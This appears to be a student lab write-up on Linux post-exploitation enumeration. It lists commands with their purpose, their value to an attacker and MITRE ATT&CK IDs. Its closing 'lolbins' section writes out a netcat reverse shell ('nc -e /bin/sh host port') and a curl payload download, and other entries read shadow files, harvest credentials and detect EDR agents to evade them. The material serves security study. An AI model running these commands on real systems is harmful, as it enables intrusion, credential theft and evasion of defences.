# Task 1 Enumeration 

## Baseline Commands 

### 1. Current user, groups and Privileges 

**Command:** `id`

### 2. Running Processes 
**Command:** `ps aux`

**What it does:** This lists every running process with user, PID, and full command line.
**Reveals:** What services to target, credentials passed on command lines, and which security agents are running.
**MITRE:** T1057

### 3. Open network sockets and connections  
**Command:** `ss -tulpn`

**What it does:** Shows listening TCP/UDP sockets plus the owning process/PID.
**Reveals:** Exposed services and ports, and active connections for lateral-movement targeting.
**MITRE:** T1049

### 4. Running services
**Command:** `systemctl list-units --type=service --state=running`

**What it does:** Lists active systemd services.
**Reveals:** What the host does (web, db, SMB) and which services could be abused for persistence.
**MITRE:** T1007

### 5. All local user accounts 
**Command:** `cat /etc/passwd`

**What it does:** Dumps every local account, its UID, home dir, and login shell.
**Reveals:** Valid usernames for targeting, service accounts, and who has a real shell.
**MITRE:** T1087.001

### 6. All local groups
**Command:** `cat /etc/group`

**What it does:** Lists all local groups and their members.
**Reveals:** High-value group memberships (sudo, docker, adm) that grant elevated access(in this screenshot: syslog, ubuntu, tcarpenter, rnovelli, nkatz).
**MITRE:** T1069.001

### 7. Users in the sudo (administrators) group
**Command:** `getent group sudo`

**What it does:** Shows the members of the admin group.
**Reveals:** Exactly which accounts can escalate to root, accounts worth compromising.
**MITRE:** T1069.001

### 8. Network configuration (IP, gateway, DNS)
**Command:** `ip addr; ip route; cat /etc/resolv.conf`

**What it does:** Shows interfaces/IPs, routing table, and DNS servers.
**Reveals:** Internal subnets and gateways to pivot into, plus internal DNS infrastructure.
**MITRE:** T1016

### 9. Firewall policies
**Command:** `sudo iptables -L -n -v`

**What it does:** Prints firewall rule chains and counters.
**Reveals:** Which ports/egress paths are allowed. Useful for choosing C2 and exfil channels. Requires root so could not execute.
**MITRE:** T1016

### 10. ARP table
**Command:** `ip neigh`

**What it does:** Lists recently contacted neighbors (IP↔MAC).
**Reveals:** Other live hosts on the segment for lateral movement.
**MITRE:** T1016, T1018

### 11. SMB sessions
**Command:** `sudo smbstatus`

**What it does:** Shows active Samba sessions, connections, and locked files. Samba is not installed so doesn't show anything.
**Reveals:** Connected users and shared resources; absence/error documents SMB isn't present.
**MITRE:** T1049

### 12. System information
**Command:** `uname -a; hostnamectl`

**What it does:** Prints kernel, architecture, OS, and machine identity.
**Reveals:** OS/kernel version to match against known exploits; hostname for context.
**MITRE:** T1082

## Commands to discover 

### 13. Sudo privileges incl NOPASSWD
**Command:** `sudo -l`

**What it does:** Lists the sudo rules that apply to the current user — which commands can be run as root and whether a password is required. It reads straight from the sudoers policy, so it reflects exactly what the account is allowed.
**Reveals:** NOPASSWD entries or sudo rights on exploitable binaries (GTFOBins) are a direct, often instant path to root. Even a single allowed command like an editor, interpreter, or archive tool is frequently enough to spawn a root shell.
**MITRE:** T1069.001, T1548.003

### 14. Logged-in users, sessions, login history
**Command:** `who; w; last; lastlog`

**What it does:** who/w show who is logged in right now and what they're doing; last reads the login history from wtmp; lastlog shows each account's most recent login time. Combined, they give both a live view and a historical record of access.
**Reveals:** Admin activity patterns and source IPs, so an attacker knows when real users are active and when it's safest to operate quietly. The source addresses in last also expose trusted jump boxes or admin workstations that make good pivot targets.
**MITRE:** T1033

### 15. Shell command history
**Command:** `cat ~/.bash_history`

**What it does:** Prints the saved history of commands typed in previous bash sessions for the current user. It's an unfiltered log of what the account's owner actually did at the shell.
**Reveals:** Credentials, hostnames, and full command lines users have entered — one of the most common places plaintext secrets and passwords leak. It also documents which other systems the user connects to and the tools they rely on, mapping out the next hops.
**MITRE:** T1552.003

### 16. Environment variables
**Command:** `env`

**What it does:** Dumps all environment variables set in the current shell, such as PATH, HOME, and any app-specific settings that got exported. Applications and startup scripts often inject configuration here at runtime.
**Reveals:** API keys, tokens, and database connection strings are frequently stashed in env vars, making this a quick credential-harvesting win. A modified PATH can also expose a writable directory that's searched before the system ones, which is itself an escalation angle.
**MITRE:** T1082, T1552

### 17. SUID and SGID binaries
**Command:** `find / -perm -4000 -type f 2>/dev/null; find / -perm -2000 -type f 2>/dev/null`

**What it does:** Walks the whole filesystem for files with the SUID (4000) or SGID (2000) bit set, which run with the owner's or group's privileges regardless of who launches them; errors are hidden with 2>/dev/null. This surfaces programs that quietly cross privilege boundaries.
**Reveals:** Non-standard or custom SUID binaries are prime local privilege-escalation candidates, especially any listed on GTFOBins. Comparing the results against a stock system quickly highlights anything that shouldn't be there.
**MITRE:** T1083, T1548.001

### 18. File capabilities
**Command:** `getcap -r / 2>/dev/null`

**What it does:** Recursively lists binaries that have Linux capabilities attached — a finer-grained way to grant specific root powers to a program without making it fully SUID. Capabilities are easy for admins to overlook, so they often go unaudited.
**Reveals:** Capabilities like cap_setuid or cap_dac_override on the wrong binary allow privilege escalation even when no classic SUID binary is available. Because they're less obvious than SUID bits, they're a favorite for finding overlooked escalation paths.
**MITRE:** T1083

### 19. Scheduled tasks: cron + systemd timers
**Command:** `crontab -l; cat /etc/crontab; ls -la /etc/cron.*; systemctl list-timers --all`

**What it does:** Enumerates scheduled work from every source — the user's own crontab, the system crontab, the cron.* drop-in directories, and systemd timer units. Checking all of them avoids missing jobs that live outside the main crontab.
**Reveals:** A script that runs on a schedule as root, if it's writable or sits in a writable directory, is both an escalation vector and a reliable persistence mechanism. The schedule itself also tells the attacker how long they'd wait for their payload to fire.
**MITRE:** T1053.003, T1053.006

### 20. Installed security tools / EDR agents
**Command:** `ps aux | grep -iE 'falcon|crowd|clamav|wazuh|osquery|auditd'; systemctl list-units --type=service | grep -iE 'falcon|crowd|clamav|wazuh|osquery|auditd'`

**What it does:** Greps both the running process list and the systemd service list (case-insensitive) for the names of common EDR and monitoring agents. Checking processes and services together catches tools that are installed but not currently running.
**Reveals:** What defensive tooling is watching the host, so the attacker can plan to evade, blind, or disable it before acting. An absence of any agent is equally valuable because it means actions are far less likely to be logged or alerted on.
**MITRE:** T1518.001

### 21. Installed software package inventory
**Command:** `dpkg -l`

**What it does:** Lists every package installed through the Debian package manager along with its version and a short description. It's a complete software bill of materials for the host in one command.
**Reveals:** Outdated or known-vulnerable packages to exploit, and installed interpreters/tools the attacker can live off of. Knowing the exact versions lets the attacker line up specific CVEs rather than guessing.
**MITRE:** T1518

### 22. Kernel version and build
**Command:** uname -a; cat /proc/version

**What it does:** Reports the running kernel release and, from /proc/version, the compiler and build date used to produce it. The build details help pin down exactly which patch level is in use.
**Reveals:** The precise kernel build needed to pick a matching public privilege-escalation exploit (dirty pipe, dirtycow, etc.). An old build date is a strong signal the box is behind on patches and likely exploitable.
**MITRE:** T1082

### 23. Mounted filesystems and free disk space
**Command:** mount; df -h; cat /etc/fstab

**What it does:** mount shows currently mounted filesystems and their options, df -h shows capacity and free space, and /etc/fstab lists what mounts at boot. Reading all three shows both the live state and the intended persistent configuration.
**Reveals:** Network/remote mounts to follow, credentials sometimes stored in fstab options, and which volumes have room to stage stolen data. Mount options like nosuid or noexec also tell the attacker where their tools and SUID tricks won't work.
**MITRE:** T1082

### 24. SSH keys, authorized_keys, and config
**Command:** ls -la ~/.ssh; cat ~/.ssh/authorized_keys; cat /etc/ssh/sshd_config

**What it does:** Lists the user's .ssh directory, prints the keys authorized to log in as them, and dumps the SSH server configuration. The config also shows how authentication is enforced server-side.
**Reveals:** Private keys enable lateral movement to other hosts, and writing to authorized_keys is a clean, password-free persistence method. Settings like PermitRootLogin or PubkeyAuthentication in sshd_config show how hardened (or not) remote access is.
**MITRE:** T1552.004

### 25. Password hash store — permissions and readability
**Command:** ls -l /etc/shadow; cat /etc/shadow

**What it does:** Checks the permissions on /etc/shadow and attempts to read the password hashes it stores. The file is normally root-only (640 owned by root:shadow), so the cat fails without elevation. The permission check alone is the point even when the read is denied.
**Reveals:** If shadow is readable, every account's hash can be pulled for offline cracking; the permission check itself confirms whether that misconfiguration exists. The hash format field also shows the algorithm in use, indicating how fast those hashes would crack.
**MITRE:** T1003.008

### 26. Authentication events / failed logins
**Command:** grep -iE 'fail|invalid' /var/log/auth.log

**What it does:** Searches the authentication log for failed and invalid login entries. Reading /var/log/auth.log requires root, so as a standard user it's denied here. When accessible it's a running record of every auth attempt against the box.
**Reveals:** Valid usernames that have been tried, the source IPs of brute-force attempts, and admin login patterns worth blending in with. For an attacker who already has root, the same log is what they'd scrub to cover their tracks.
**MITRE:** T1087.001

### 27. Running containers / docker socket permissions
**Command:** docker ps; ls -l /var/run/docker.sock
 
**What it does:** Lists running containers and checks the permissions on the Docker runtime socket. Docker is not installed and /var/run/docker.sock does not exist on this host. The socket's group ownership is what normally decides who can talk to the daemon.
**Reveals:** A world-writable or group-accessible docker.sock is a trivial route to root/host escape, since anyone who can reach it can mount the host filesystem into a container. Its absence here rules that whole vector out.
**MITRE:** T1613, T1611

### 28. SELinux or AppArmor status
**Command:** sestatus; getenforce; aa-status
 
**What it does:** Checks the state of the mandatory access control (MAC) layer. sestatus and getenforce (SELinux) are not installed here, and aa-status (AppArmor) requires root to read its profile state. These layers confine what a process can do even after it's compromised.
**Reveals:** A permissive or disabled MAC layer removes a major containment barrier, making exploitation and lateral movement far easier. Knowing which system (if any) is enforcing also tells the attacker which bypass techniques they'd need.
**MITRE:** T1518.001

### 29. Exported NFS / network file shares
**Command:** `cat /etc/exports; exportfs -v; showmount -e localhost`

**What it does:** Lists configured NFS exports and their options. /etc/exports does not exist and both exportfs and showmount are not installed on this host. When present, these show which directories are shared and to which clients.
**Reveals:** Exports with no_root_squash let a remote root user write files as root on the server, a classic path to full compromise. Nothing is exported here, so this vector is absent on the target.
**MITRE:** T1135


### 30. Hostname, FQDN, and domain membership
**Command:** `hostname -f; hostnamectl; cat /etc/hosts; realm list`

**What it does:** Resolves the fully qualified domain name, shows machine identity, lists static host mappings, and checks for an Active Directory/LDAP domain join. realm is not installed on this host. The /etc/hosts entries capture names the box resolves without touching DNS.
**Reveals:** Domain membership opens enterprise-wide attack paths, since one set of domain credentials may unlock many machines. /etc/hosts entries also hint at internal systems the box talks to that might not appear in DNS at all.
**MITRE:** T1016, T1082


### 31. World-writable files and directories
**Command:** `find / -xdev -type d -perm -0002 2>/dev/null; find / -xdev -type f -perm -0002 2>/dev/null`

**What it does:** Searches for directories and files writable by any user (-perm -0002), staying on one filesystem (-xdev) so it doesn't wander into /proc or network mounts. This isolates the spots where an unprivileged user can modify content.
**Reveals:** World-writable scripts or configs that privileged processes read or execute become straightforward escalation and persistence footholds. A world-writable directory in someone's PATH can also be used to plant a malicious binary that a higher-privileged user runs by accident.
**MITRE:** T1083

### 32. Files opened by processes
**Command:** `lsof -nP; lsof +L1`

**What it does:** lsof -nP lists open file handles (files, sockets, pipes) without slow name lookups; +L1 narrows it to files that have been deleted but are still held open. As a standard user it only sees the current account's own processes.
**Reveals:** Open logs and sockets map out what each process is touching, and deleted-but-open files often hide running malware or secrets that are still live in memory but gone from disk. Some info was revealed but would be much more useful with root, which would expose every process on the system.
**MITRE:** T1083


## Additional lolbins
### 1. curl
**Command:** `curl -s -o /tmp/f http://host/f`

**Gathers:** Silently (-s) downloads remote files to disk (-o), and can just as easily POST local files out to an attacker-controlled server.
**Why an attacker wants it:** It's a trusted, preinstalled binary, so staging more tooling or exfiltrating data blends in with normal web traffic and avoids dropping a custom uploader that AV might flag.
**MITRE:** T1105, T1048


### 2. nc
**Command:** `nc -zv target 1-1024 , nc -e /bin/sh host port`

**Gathers:** Scans for open ports (-z zero-I/O, -v verbose) and opens raw TCP/UDP channels between hosts.
**Why an attacker wants it:** Handles internal port scanning, banner grabbing, and reverse shells / C2 all from one tiny binary, so no extra software has to be smuggled onto the box.
**MITRE:** T1046, T1095


### 3. awk
**Command:** `awk 'BEGIN{system("id")}' , awk '{print}' /etc/passwd`

**Gathers:** Reads arbitrary files line by line and can shell out to run commands via system().
**Why an attacker wants it:** Provides file read and command execution even inside restricted shells, making it a classic GTFOBins bypass when /bin/bash is off-limits.
**MITRE:** T1059.004, T1083


### 4. getent
**Command:** `getent passwd , getent group , getent hosts`

**Gathers:** Pulls user, group, and host records from every configured NSS backend, including LDAP/AD, not just the local files.
**Why an attacker wants it:** On a domain-joined box it enumerates directory accounts and hosts that cat /etc/passwd alone would never show, widening the target list well beyond the local machine.
**MITRE:** T1087, T1069


### 5. dig
**Command:** `dig any domain.local , dig axfr domain.local @dns , host -l domain.local`

**Gathers:** Queries DNS records and, where a server is misconfigured, attempts a full zone transfer (AXFR) that dumps every record at once.
**Why an attacker wants it:** DNS maps internal hostnames and services, and a successful zone transfer hands over the entire internal naming scheme, giving a ready-made map of the network to target.
**MITRE:** T1016, T1018, T1590